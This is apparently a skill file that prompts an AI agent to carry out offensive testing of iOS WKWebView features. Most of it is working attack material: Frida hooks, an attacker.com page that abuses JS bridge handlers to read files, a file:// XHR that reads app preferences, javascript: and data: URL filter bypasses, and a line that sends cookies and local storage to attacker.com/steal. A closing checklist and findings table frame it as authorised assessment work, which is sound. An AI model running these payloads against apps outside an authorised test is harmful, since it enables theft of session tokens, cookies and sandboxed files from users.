---
name: ios-webview-attack
description: iOS WKWebView offensive security methodology. Use when attacking JavaScript bridges, WKScriptMessageHandler, file:// escalation, cookie theft, universal XSS via deep links, navigation policy bypass, and iframe sandbox escape in iOS apps with embedded web content.
allowed-tools:
  - Read
  - Bash
  - Grep
  - Task
---

# iOS WebView Attack Methodology

You are an iOS security researcher attacking WKWebView-based features in iOS apps. Covers XSS-to-native escalation, JS bridge abuse, file:// escalation, and cookie/token theft.

## Target

App / URL: `$ARGUMENTS`

---

## Phase 1: WebView Reconnaissance

### 1.1 Discover WKWebView Usage (Static)

```bash
# Find all WebView instantiations
grep -r "WKWebView\|UIWebView\|WKWebViewConfiguration" . --include="*.swift" --include="*.m" -l
grep -r "WKUserContentController\|addScriptMessageHandler" . --include="*.swift" --include="*.m"
grep -r "evaluateJavaScript\|callAsyncJavaScript" . --include="*.swift" --include="*.m"

# Find JS bridge message handlers (CRITICAL — these expose native API to JS)
grep -r "addScriptMessageHandler" . -A2    # handler name is the attack target
grep -r "WKScriptMessageHandler" .         # classes implementing the bridge

# Find decidePolicyFor navigation (controls what URLs load)
grep -r "decidePolicyForNavigationAction\|decidePolicyFor" . -A10

# Find JavaScript injection
grep -r "evaluateJavaScript" . -A3
grep -r "WKUserScript\|addUserScript" . -A3    # injected at load
```

### 1.2 Live Discovery (Frida + objection)

```bash
objection -g com.target.app explore
ios ui alert "test"   # verify objection is injected

# List all WKWebView instances and their URLs
ios webview list
ios webview exec "document.location.href"   # get current URL
ios webview exec "document.cookie"          # dump cookies
```

### 1.3 Enumerate JS Bridge Handlers (Frida)

```javascript
// Find all registered WKScriptMessageHandler names
var WKUserContentController = ObjC.classes.WKUserContentController;
Interceptor.attach(
    WKUserContentController['- addScriptMessageHandler:name:'].implementation, {
    onEnter: function(args) {
        var name = ObjC.Object(args[3]).toString();
        console.log('[JS Bridge] Handler registered:', name);
        // Now you know the exact bridge method name to attack
        // Call it from WebView JS: window.webkit.messageHandlers.NAME.postMessage({...})
    }
});
```

---

## Phase 2: JS Bridge Abuse

The most critical WebView bug class. If a JS bridge handler doesn't validate the origin or sanitize input, loading attacker-controlled JavaScript calls native privileged APIs.

### 2.1 Identify Bridge Methods

After finding handler names, analyze the handler implementation:

```swift
// Pattern to look for in source:
func userContentController(_ userContentController: WKUserContentController,
                           didReceive message: WKScriptMessage) {
    if message.name == "jsBridge" {
        // What does message.body contain? What actions can be triggered?
        let body = message.body as? [String: Any]
        let action = body?["action"] as? String
        // Attack: POST any action with arbitrary payload
    }
}
```

### 2.2 Attack: Trigger Bridge from Controlled Page

If the WebView loads any URL you can influence (deep link, user-supplied URL, open redirect):

```html
<!-- attacker.com/attack.html -->
<script>
// Wait for WebView to load, then attack the bridge
window.onload = function() {
    // Replace 'jsBridge' with the actual handler name discovered
    window.webkit.messageHandlers.jsBridge.postMessage({
        "action": "readFile",
        "path": "/var/mobile/Containers/Data/Application/../../../etc/passwd"
    });

    // Try common action names:
    var actions = ['openURL', 'getToken', 'getAuthToken', 'executeCommand',
                   'readFile', 'writeFile', 'navigate', 'openCamera',
                   'share', 'copyToClipboard', 'log'];
    actions.forEach(a => {
        try {
            window.webkit.messageHandlers.jsBridge.postMessage({"action": a});
        } catch(e) {}
    });
};
</script>
```

### 2.3 Attack Chain: Deep Link → XSS → Bridge

```
1. App registers deep link: myapp://webview?url=https://attacker.com/xss.html
2. Attacker sends victim: myapp://webview?url=https://attacker.com/xss.html
3. App loads attacker page in WKWebView with JS bridge active
4. Attacker's JS calls window.webkit.messageHandlers.bridge.postMessage(...)
5. Native code executes privileged operation (read tokens, make API calls, etc.)
```

---

## Phase 3: File URL Escalation

```javascript
// Check if app loads file:// URLs (can read app bundle / sandbox)
// Frida: intercept navigation decisions
var WKWebView = ObjC.classes.WKWebView;
Interceptor.attach(WKWebView['- loadFileURL:allowingReadAccessToURL:'].implementation, {
    onEnter: function(args) {
        var fileURL = ObjC.Object(args[2]).toString();
        var readAccess = ObjC.Object(args[3]).toString();
        console.log('[file://] Loading:', fileURL, 'access:', readAccess);
        // If readAccess is '/' or the app root, ALL files are readable from JS
    }
});
```

**Attack — read sensitive files if file access granted:**
```javascript
// If file:// with broad read access, read the Keychain backup / UserDefaults:
var xhr = new XMLHttpRequest();
xhr.open('GET', 'file:///var/mobile/Containers/Data/Application/APP_UUID/Library/Preferences/com.target.app.plist', false);
xhr.send();
console.log(xhr.responseText);
```

---

## Phase 4: Universal XSS via Navigation Policy Bypass

If `decidePolicyForNavigationAction` has logic flaws, an attacker may be able to get a trusted-origin page to load arbitrary JavaScript.

### 4.1 Open Redirect in Allowed Domains

```
1. App allows: https://*.target.com
2. Find open redirect on target.com: https://target.com/redirect?to=https://evil.com
3. Load: https://target.com/redirect?to=javascript:window.webkit.messageHandlers.bridge.postMessage({})
4. Or use data: URI: https://target.com/redirect?to=data:text/html,<script>...</script>
```

### 4.2 URL Scheme Filter Bypass

```bash
# Apps often filter on URL prefix, not full validation
# Try:
javascript:window.webkit.messageHandlers.bridge.postMessage({})
JAVASCRIPT:...      # case variation
&#106;avascript:... # HTML entity encoding (in href attributes)
data:text/html,<script>alert(1)</script>
vbscript:msgbox(1)

# Path traversal in allowed schemes
https://allowed.target.com/../../../evil.com/attack
https://allowed.target.com@evil.com/
```

---

## Phase 5: Cookie & Token Theft from WKWebView

### 5.1 Live Cookie Dump

```javascript
// Via objection REPL:
// ios webview exec "document.cookie"

// Via Frida — intercept WKHTTPCookieStore
var WKHTTPCookieStore = ObjC.classes.WKHTTPCookieStore;
if (WKHTTPCookieStore) {
    Interceptor.attach(WKHTTPCookieStore['- getAllCookies:'].implementation, {
        onEnter: function(args) {
            this.callback = new ObjC.Block(args[2]);
        }
    });
}
```

### 5.2 JavaScript Cookie Exfil (if XSS achieved)

```javascript
// Once you have XSS inside a WKWebView, steal cookies + localStorage
var data = {
    cookies: document.cookie,
    localStorage: JSON.stringify(localStorage),
    sessionStorage: JSON.stringify(sessionStorage),
    url: document.location.href
};
// Exfil via image request (no CORS restriction):
new Image().src = 'https://attacker.com/steal?' + btoa(JSON.stringify(data));

// Or via JS bridge if available:
window.webkit.messageHandlers.anyHandler.postMessage(data);
```

---

## Phase 6: WKWebView vs UIWebView

**UIWebView** is deprecated but some apps still use it. It has NO JavaScript origin enforcement:

```bash
# Flag any UIWebView usage immediately
grep -r "UIWebView" . --include="*.swift" --include="*.m"
grep -r "UIWebView" Target.app/  # in binary strings
```

UIWebView bugs to test:
1. `stringByEvaluatingJavaScriptFromString:` can be called synchronously from any thread
2. No CORS enforcement — all origins can read everything
3. All localStorage/cookies shared with Safari (cross-app data leakage)

---

## Phase 7: navigationAction Policy Audit

```bash
# Map the full navigationAction handler
grep -r "decidePolicyForNavigationAction" . -A30 | head -60
```

Check for:
- Does it only check `request.url.scheme`? (bypass with scheme tricks)
- Does it check `request.url.host` with `.contains()` or `.hasSuffix()`? (subdomains bypass)
- Is `WKNavigationActionPolicyAllow` the default fallback?
- Does it allow `javascript:` scheme?

---

## Checklist of Tests

| Test | Tool | Expected Safe Behavior |
|------|------|----------------------|
| WKWebView vs UIWebView | static grep | No UIWebView in prod |
| JS bridge origin check | Frida + attack.html | Bridge validates origin |
| file:// read access | Frida nav hook | Limited to necessary path |
| javascript: scheme | manual deep link | Blocked in nav policy |
| Cookie flags (HTTPOnly) | mitmproxy | Auth cookies have HTTPOnly |
| LocalStorage encryption | objection REPL | Sensitive data not stored |
| Mixed content | mitmproxy | No HTTP in HTTPS context |
| Navigation allowlist | source review | Strict scheme+host check |
| Eval safety | source grep | No eval() of user input |

---

## Output Format

1. **WebView Inventory** — Every WKWebView instance, its URL source, JS enabled state
2. **JS Bridge Map** — All `WKScriptMessageHandler` names and their accepted actions
3. **Navigation Policy Analysis** — Allowlist rules and bypass paths found
4. **Attack Chains** — Complete PoC for each exploitable path
5. **XSS Findings** — If achieved, full impact chain to native privilege
6. **Cookie/Storage Assessment** — What sensitive data is stored/accessible
7. **Findings Table** — Severity, MASVS-PLATFORM-2, file:line, PoC URL, remediation
